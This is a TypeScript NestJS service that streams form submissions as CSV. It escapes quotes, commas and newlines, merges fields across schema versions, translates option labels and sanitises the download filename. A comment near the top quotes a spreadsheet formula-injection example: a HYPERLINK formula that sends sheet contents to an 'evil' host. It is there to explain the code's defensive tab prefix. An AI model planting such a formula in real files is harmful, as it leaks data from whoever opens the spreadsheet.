import { Injectable } from '@nestjs/common';
import { Readable } from 'node:stream';

import type { FormField } from '../forms/types/form-schema.types';
import type { Submission } from './entities/submission.entity';

interface CsvColumn {
  id: string;
  header: string;
}

/** PRD §9: "caps at 10,000 responses." */
export const CSV_EXPORT_MAX_ROWS = 10_000;

/**
 * PRD §9's export paragraph, which is the densest in the document. Kept out of
 * SubmissionsService because none of it touches the database — it is a pure
 * transformation of rows into bytes, and that is what makes it testable
 * without Postgres.
 */
@Injectable()
export class CsvExportService {
  /**
   * PRD §9: "Escape quotes/newlines/delimiters and neutralize spreadsheet
   * formula injection."
   *
   * The formula guard is the half a CSV library will not do for you. Excel,
   * Sheets and LibreOffice execute a cell beginning =, +, - or @ on open, so
   * an answer of `=HYPERLINK("http://evil/?"&A1,"Click")` exfiltrates the
   * sheet when the form owner opens their own export. A leading tab
   * neutralises it and is visually identical in the cell.
   */
  escapeCell(value: string | string[] | null | undefined): string {
    if (value === null || value === undefined) return '';

    // A checkbox answer is a list; PRD §9's detail view joins them for display.
    let text = Array.isArray(value) ? value.join('; ') : value;

    if (/^[=+\-@\t\r]/.test(text)) {
      text = `\t${text}`;
    }

    // RFC 4180: a field containing a quote, comma or newline is quoted, and
    // inner quotes are doubled.
    if (/[",\n\r]/.test(text)) {
      text = `"${text.replace(/"/g, '""')}"`;
    }

    return text;
  }

  /**
   * PRD §9: "a union of stable field IDs across snapshots; use readable labels
   * plus short ID suffixes for duplicate labels."
   *
   * The union is the point. Republishing changes the field set, so a response
   * from version 1 and one from version 3 may carry different fields — and
   * both have to appear as columns or the export silently loses answers.
   */
  buildColumns(submissions: Submission[]): CsvColumn[] {
    const fieldsById = new Map<string, FormField>();

    for (const submission of submissions) {
      for (const field of submission.schemaSnapshot.fields) {
        // First occurrence wins, so one label is used consistently for a
        // field whose label changed between publications.
        if (!fieldsById.has(field.id)) fieldsById.set(field.id, field);
      }
    }

    const labelCounts = new Map<string, number>();
    for (const field of fieldsById.values()) {
      labelCounts.set(field.label, (labelCounts.get(field.label) ?? 0) + 1);
    }

    return [...fieldsById.entries()].map(([id, field]) => ({
      id,
      // Two fields sharing a label would otherwise produce two identical
      // headers, and the owner could not tell the columns apart.
      header:
        (labelCounts.get(field.label) ?? 0) > 1
          ? `${field.label} (${id.slice(-6)})`
          : field.label,
    }));
  }

  /**
   * PRD §9: "Translate option IDs using each response snapshot."
   *
   * Per-response, not per-form: if an option was renamed between publications,
   * each row renders with the label that was on screen when it was answered.
   */
  private renderAnswer(submission: Submission, fieldId: string): string {
    const value = submission.answers[fieldId];
    if (value === undefined || value === null) return '';

    const field = submission.schemaSnapshot.fields.find(
      (candidate) => candidate.id === fieldId,
    );

    if (!field?.options) return this.escapeCell(value);

    const options = field.options;
    const labelFor = (optionId: string) =>
      options.find((option) => option.id === optionId)?.label ?? optionId;

    return this.escapeCell(
      Array.isArray(value) ? value.map(labelFor) : labelFor(String(value)),
    );
  }

  /** The whole file as one string. Used by the tests; `stream` is the real path. */
  render(submissions: Submission[]): string {
    return [...this.rows(submissions)].join('');
  }

  /**
   * PRD §9: "streams output". A 10,000-row export built as a single string
   * would be tens of megabytes resident for every concurrent export.
   */
  stream(submissions: Submission[]): Readable {
    return Readable.from(this.rows(submissions));
  }

  private *rows(submissions: Submission[]): Generator<string> {
    const columns = this.buildColumns(submissions);

    // PRD §9: "Empty exports include headers."
    yield `${[
      'Response ID',
      'Submitted at (UTC)',
      ...columns.map((column) => this.escapeCell(column.header)),
    ].join(',')}\n`;

    for (const submission of submissions) {
      yield `${[
        submission.id,
        submission.createdAt.toISOString(),
        ...columns.map((column) => this.renderAnswer(submission, column.id)),
      ].join(',')}\n`;
    }
  }
}

/**
 * The filename comes from a user-controlled title, so a quote or newline in it
 * would break out of the Content-Disposition header.
 */
export const sanitizeFilename = (title: string): string =>
  title
    .replace(/[^\w\- ]/g, '')
    .trim()
    .slice(0, 60) || 'responses';
